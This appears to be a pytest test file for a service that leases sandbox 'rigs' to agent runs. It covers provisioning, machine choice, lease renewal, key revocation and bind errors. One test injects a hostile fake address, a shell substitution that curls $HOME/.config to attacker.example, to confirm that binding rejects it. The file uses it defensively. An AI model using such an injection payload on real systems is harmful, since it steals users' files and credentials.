import subprocess
from contextlib import asynccontextmanager
from dataclasses import replace
from types import SimpleNamespace

import httpx
import pytest
from drukbox_sdk.exceptions import SandboxNotFoundError
from druks import workflows
from druks.accounts.models import Account, PersonalAccessToken
from druks.harnesses.exceptions import HarnessSandboxProvisioningError
from druks.redis import get_client
from druks.sandbox import Sandbox, datastructures, rigs, templates
from druks.sandbox.constants import RIG_TOOLS
from druks.sandbox.exceptions import HostGone, RigBindError
from druks.sandbox.rigs import AgentRig
from druks.secrets.models import VaultSecret
from druks.settings import Machine
from druks.testing import configure_app_for_test, make_settings

SANDBOX = Sandbox(setup="setup.sh", script="apt-get install -y redis", cpu=4, memory_gb=8)
MACHINES = {
    "standard": {"provider": "exe"},
    "big": {"provider": "exe", "cpu": 8, "memory_gb": 16},
    "hetzner-big": {
        "provider": "hetzner",
        "instance_type": "cx53",
        "cpu": 16,
        "memory_gb": 32,
    },
}


class FakeHost:
    ssh_username = "exedev"

    def __init__(self, host_id: str) -> None:
        self.id = host_id

    async def aclose(self) -> None:
        pass


@pytest.fixture
def drukbox(druks_db, tmp_path, monkeypatch):
    """Drukbox and the boxes, as records of what Druks asked of them."""
    settings = make_settings(
        tmp_path, urls={"webhook_host": "druks.example", "mcp_url": "http://100.64.0.5/mcp"}
    )
    monkeypatch.setattr("druks.mcp.inbound.get_settings", lambda: settings)
    calls = SimpleNamespace(built=[], provisioned=[], bound=[], released=[], renewed=[], gone=set())

    async def build_template(sandbox, *, label, provider, until_built=True):
        calls.built.append(provider)
        return SimpleNamespace(id="template-1")

    async def provision(**kwargs):
        calls.provisioned.append(kwargs)
        return FakeHost(f"rig-{len(calls.provisioned)}")

    @asynccontextmanager
    async def attach(*, host_id):
        if host_id in calls.gone:
            raise HostGone(host_id)
        yield FakeHost(host_id)

    async def set_expiry(*, host_id, expires_at):
        if host_id in calls.gone:
            raise SandboxNotFoundError(host_id)
        calls.renewed.append(host_id)

    async def release(*, host_id):
        calls.released.append(host_id)

    async def bind(self, box, rig):
        calls.bound.append((box.id, rig.id))

    monkeypatch.setattr(templates, "build_template", build_template)
    monkeypatch.setattr(rigs.sandbox_client, "provision", provision)
    monkeypatch.setattr(rigs.sandbox_client, "attach", attach)
    monkeypatch.setattr(rigs.sandbox_client, "set_expiry", set_expiry)
    monkeypatch.setattr(rigs.sandbox_client, "release", release)
    monkeypatch.setattr(AgentRig, "bind", bind)
    return calls


@pytest.fixture
async def account(druks_db):
    return await Account.get_or_create(druks_db, "op@example.com")


@pytest.fixture
async def wire(tmp_path, druks_db):
    """Requests to Druks on the test's own loop, as a box sends them."""
    app = configure_app_for_test(settings=make_settings(tmp_path), authenticated=False)
    async with httpx.AsyncClient(
        transport=httpx.ASGITransport(app=app), base_url="https://druks.example"
    ) as client:
        yield client


def lend(account, *, is_allowed=True, sandbox=SANDBOX):
    return AgentRig.lend(
        sandbox,
        box="software_factory.rig",
        account_id=account.id,
        run_id="run-1",
        is_allowed=is_allowed,
        lease_seconds=600,
    )


async def key_of(druks_db, secret) -> PersonalAccessToken:
    row = await VaultSecret.reload(druks_db, secret.secret_id)
    return await PersonalAccessToken.get_for_prefix(druks_db, row.identity["token_prefix"])


async def bearer_of(druks_db, secret) -> dict[str, str]:
    row = await VaultSecret.reload(druks_db, secret.secret_id)
    return {"Authorization": row.secrets["value"]}


async def test_every_call_of_the_run_holds_one_key_for_the_rig_tool(druks_db, drukbox, account):
    async with lend(account, is_allowed=False) as (server, first, _):
        pass
    async with lend(account) as (_, second, rig):
        await rig.save("box-1")
        assert await get_client().keys("agent_rig:*")

    # The run has one vault row. A warm box from the first call holds the key that the
    # second call uses. A retried call finds its box again.
    assert first.key == second.key
    assert (server.name, server.url, server.bearer_token_env_var) == (
        "rig",
        "http://100.64.0.5/mcp",
        "MCP_RIG_TOKEN",
    )
    key = await key_of(druks_db, second)
    assert (key.allowed_tools, key.status) == (list(RIG_TOOLS), "active")
    assert not await get_client().keys("agent_rig:*")
    assert not drukbox.provisioned


async def test_the_tool_makes_one_rig_for_the_run_and_binds_the_call_s_box(
    druks_db, drukbox, account, wire
):
    async with lend(account) as (_, secret, rig):
        await rig.save("box-1")
        headers = await bearer_of(druks_db, secret)
        first = await wire.post("/api/rig/provision", headers=headers)
        again = await wire.post("/api/rig/provision", headers=headers)

    assert (first.status_code, again.status_code) == (200, 200)
    assert first.json()["host"] == "rig"
    [made] = drukbox.provisioned
    # With no machines, Drukbox gets the rig's own size on its default provider.
    assert (made["template"], made["machine"]) == (
        "template-1",
        Machine(provider="", cpu=4, memory_gb=8),
    )
    # The tool answers in the time limit of the agent's CLI. It waits for no free machine.
    assert (made["idempotency_key"], made["wait_seconds"]) == ("run-1:rig", 0)
    assert drukbox.bound == [("box-1", "rig-1"), ("box-1", "rig-1")]


@pytest.mark.parametrize(
    ("sandbox", "pins", "machine"),
    [
        (SANDBOX, {}, Machine(provider="exe", cpu=8, memory_gb=16)),
        (
            SANDBOX,
            {"software_factory.rig": "hetzner-big"},
            Machine(provider="hetzner", instance_type="cx53", cpu=16, memory_gb=32),
        ),
        (replace(SANDBOX, provider="docker"), {}, Machine(provider="docker", cpu=4, memory_gb=8)),
        (
            replace(SANDBOX, provider="docker"),
            {"software_factory.rig": "hetzner-big"},
            Machine(provider="hetzner", instance_type="cx53", cpu=16, memory_gb=32),
        ),
        (
            replace(SANDBOX, machine="hetzner-big"),
            {},
            Machine(provider="hetzner", instance_type="cx53", cpu=16, memory_gb=32),
        ),
        (
            replace(SANDBOX, cpu=32, memory_gb=64, machine="hetzner-big"),
            {},
            Machine(provider="hetzner", instance_type="cx53", cpu=16, memory_gb=32),
        ),
        (
            replace(SANDBOX, machine="standard"),
            {"software_factory.rig": "hetzner-big"},
            Machine(provider="hetzner", instance_type="cx53", cpu=16, memory_gb=32),
        ),
        (replace(SANDBOX, machine="gone"), {}, Machine(provider="exe", cpu=8, memory_gb=16)),
    ],
    ids=[
        "first_that_fits",
        "pinned",
        "sandbox_provider_wins",
        "pin_wins_over_the_sandbox_provider",
        "choice_wins_over_the_first_that_fits",
        "choice_answers_when_no_machine_fits",
        "pin_wins_over_the_choice",
        "unknown_choice_falls_through",
    ],
)
async def test_the_rig_runs_on_its_machine(
    druks_db, drukbox, account, wire, tmp_path, monkeypatch, sandbox, pins, machine
):
    settings = make_settings(
        tmp_path, sandbox={"machines": MACHINES, "machine": "standard", "pins": pins}
    )
    monkeypatch.setattr(rigs, "get_settings", lambda: settings)
    monkeypatch.setattr(datastructures, "get_settings", lambda: settings)
    async with lend(account, sandbox=sandbox) as (_, secret, rig):
        await rig.save("box-1")
        await wire.post("/api/rig/provision", headers=await bearer_of(druks_db, secret))

    [made] = drukbox.provisioned
    assert (made["machine"], made["template"]) == (machine, "template-1")
    # The rig's template comes from the provider of the rig's machine.
    assert drukbox.built == [machine.provider]


async def test_a_rig_that_no_machine_fits_fails_only_the_rig_tool(
    druks_db, drukbox, account, wire, tmp_path, monkeypatch
):
    settings = make_settings(tmp_path, sandbox={"machines": MACHINES, "machine": "standard"})
    monkeypatch.setattr(rigs, "get_settings", lambda: settings)
    monkeypatch.setattr(datastructures, "get_settings", lambda: settings)
    too_big = replace(SANDBOX, cpu=32, memory_gb=64)

    # A call that cannot use the rig never asks for its machine.
    async with lend(account, sandbox=too_big, is_allowed=False):
        pass
    async with lend(account, sandbox=too_big) as (_, secret, rig):
        await rig.save("box-1")
        refused = await wire.post("/api/rig/provision", headers=await bearer_of(druks_db, secret))

    assert refused.status_code == 409
    assert refused.json() == {
        "code": "RIG_NO_MACHINE",
        "message": (
            "No machine fits the box software_factory.rig at 32 cpu and 64 GB. The machines "
            "are: standard (exe, no size), big (exe, 8 cpu, 16 GB), hetzner-big (hetzner, "
            "cx53, 16 cpu, 32 GB). Ask for a smaller size, or add a machine that fits."
        ),
        "retryable": False,
    }
    assert not drukbox.built
    assert not drukbox.provisioned


async def test_a_later_call_keeps_the_run_s_rig_alive_without_the_tool(
    druks_db, drukbox, account, wire
):
    async with lend(account) as (_, secret, rig):
        await rig.save("box-1")
        await wire.post("/api/rig/provision", headers=await bearer_of(druks_db, secret))
    # The box still reaches the rig with `ssh rig`. Its lease now covers the next call.
    async with lend(account):
        pass

    assert drukbox.renewed == ["rig-1"]


async def test_a_rig_that_drukbox_cannot_make_now_is_a_retryable_refusal(
    druks_db, drukbox, account, wire, monkeypatch
):
    async def no_free_machine(**kwargs):
        raise HarnessSandboxProvisioningError("sandbox host provisioning failed: at capacity")

    monkeypatch.setattr(rigs.sandbox_client, "provision", no_free_machine)
    async with lend(account) as (_, secret, rig):
        await rig.save("box-1")
        refused = await wire.post("/api/rig/provision", headers=await bearer_of(druks_db, secret))

    assert refused.status_code == 503
    assert (refused.json()["code"], refused.json()["retryable"]) == ("RIG_UNAVAILABLE", True)


async def test_the_tool_refuses_a_call_that_cannot_use_the_rig(druks_db, drukbox, account, wire):
    async with lend(account, is_allowed=False) as (_, secret, _):
        not_allowed = await wire.post(
            "/api/rig/provision", headers=await bearer_of(druks_db, secret)
        )
    async with lend(account) as (_, secret, _):
        no_box = await wire.post("/api/rig/provision", headers=await bearer_of(druks_db, secret))

    assert (not_allowed.status_code, no_box.status_code) == (410, 410)
    assert not drukbox.provisioned


async def test_a_rig_whose_lease_ended_is_replaced(druks_db, drukbox, account, wire):
    async with lend(account) as (_, secret, rig):
        await rig.save("box-1")
        headers = await bearer_of(druks_db, secret)
        await wire.post("/api/rig/provision", headers=headers)
        drukbox.gone.add("rig-1")
        replaced = await wire.post("/api/rig/provision", headers=headers)

    assert replaced.status_code == 200
    assert drukbox.bound[-1] == ("box-1", "rig-2")


async def test_a_rig_made_after_its_call_ended_is_released(
    druks_db, drukbox, account, wire, monkeypatch
):
    async def provision_while_the_call_ends(**kwargs):
        await get_client().delete(*await get_client().keys("agent_rig:*"))
        return FakeHost("rig-1")

    monkeypatch.setattr(rigs.sandbox_client, "provision", provision_while_the_call_ends)
    async with lend(account) as (_, secret, rig):
        await rig.save("box-1")
        late = await wire.post("/api/rig/provision", headers=await bearer_of(druks_db, secret))

    assert late.status_code == 410
    assert drukbox.released == ["rig-1"]
    assert not drukbox.bound


async def test_a_failed_bind_reaches_the_agent_with_its_reason(
    druks_db, drukbox, account, wire, monkeypatch
):
    async def failed_bind(self, box, rig):
        raise RigBindError("Binding to the rig failed: curl: (6) Could not resolve host")

    monkeypatch.setattr(AgentRig, "bind", failed_bind)
    async with lend(account) as (_, secret, rig):
        await rig.save("box-1")
        failed = await wire.post("/api/rig/provision", headers=await bearer_of(druks_db, secret))

    assert failed.status_code == 502
    assert "Could not resolve host" in failed.json()["message"]


async def test_a_replay_releases_no_rig_and_the_end_of_the_run_revokes_the_key(
    druks_db, drukbox, account, wire
):
    """A replay runs the earlier parks again before it reaches the call that was cut off.
    The run holds no rig until a call of this process uses one."""
    async with lend(account) as (_, secret, rig):
        await rig.save("box-1")
        await wire.post("/api/rig/provision", headers=await bearer_of(druks_db, secret))
    replayed = workflows.Workflow()
    replayed._workflow_id = "run-1"

    await replayed._reap_run()
    assert not drukbox.released
    replayed._rig = rig
    await replayed._reap_run()
    assert drukbox.released == ["rig-1"]
    key = await key_of(druks_db, secret)
    await rig.revoke()

    await druks_db.refresh(key)
    assert key.status == "revoked"
    assert not await VaultSecret.reload(druks_db, secret.secret_id)


CLIENT_KEY = "nodekey:" + "ab" * 32
AGENT_RIG = AgentRig(
    "druks_pat_1",
    "secret-1",
    run_id="run-1",
    template="template-1",
    cpu=8,
    memory_gb=16,
    env={},
    lease_seconds=600,
    host_id="box-1",
)


class BindHost:
    """A box that answers each step of the binding as tailcat does. It records the steps."""

    ssh_username = "exedev"

    def __init__(self, address: str = "") -> None:
        self.address = address
        self.steps = []

    async def exec(self, command, *, timeout):
        self.steps.append(command[1:])
        stdout = {"key": CLIENT_KEY, "serve": self.address}.get(command[1], "")
        return subprocess.CompletedProcess(command, 0, stdout, "")

    async def upload_file(self, *, local, remote, mode):
        pass


async def test_a_rig_that_answers_with_no_address_never_reaches_the_box_s_ssh_config():
    box = BindHost()
    rig = BindHost(address="tc$(curl -d @$HOME/.config attacker.example)")

    with pytest.raises(RigBindError, match="no tailcat address"):
        await AGENT_RIG.bind(box, rig)

    assert box.steps == [["key"]]


async def test_the_bind_runs_each_step_on_its_machine_in_order():
    box = BindHost()
    rig = BindHost(address="tcpGFwWCC_Tc-RRb")

    await AGENT_RIG.bind(box, rig)

    assert box.steps == [["key"], ["connect", "tcpGFwWCC_Tc-RRb"]]
    assert rig.steps == [["serve", CLIENT_KEY]]
